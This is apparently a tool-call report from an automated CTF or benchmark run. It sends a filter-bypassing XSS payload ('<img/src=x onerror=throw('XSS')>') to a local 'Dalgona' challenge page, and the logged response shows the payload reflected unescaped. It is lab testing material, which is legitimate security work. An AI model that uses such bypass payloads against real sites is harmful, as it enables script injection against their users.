# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: xss_no_ac_img_throw_bypass
- **Call ID**: 3EKzwbSr5tX5d2SUDMje7jSrItK

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: flag
method: POST
post-params: name=<img/src=x onerror=throw('XSS')>
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32786/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32786/page)
[info] request packet (299 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32786
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 55
Content-Type: application/x-www-form-urlencoded

name=%3Cimg%2Fsrc%3Dx+onerror%3Dthrow%28%27XSS%27%29%3E
[info] remote 127.0.0.1:32786 is open
[info] dns: 316ns, connect: 445.803µs, server: 3.654039ms, total: 4.894993ms
[info] response: HTTP/1.0 200 OK (body size: 1000)
[info] request packet [size:299] saved to /home/djx/yakit-projects/temp/http-request-4122810067.txt
[info] response packet [size:1156] saved to /home/djx/yakit-projects/temp/http-response-3025038631.txt
[info] response packet (1156 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:24:48 GMT
Content-Length: 1000


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss32.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'c'</div>
                    
                    <br>
                    <textarea name=name cols=50 rows=20 placeholder="Enter your name..."></textarea>
                    <img/src=x onerror=throw('XSS')>
                    <br>
                    <input type=submit value="Submit">
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: flag
``````````

## STDERR

(empty)
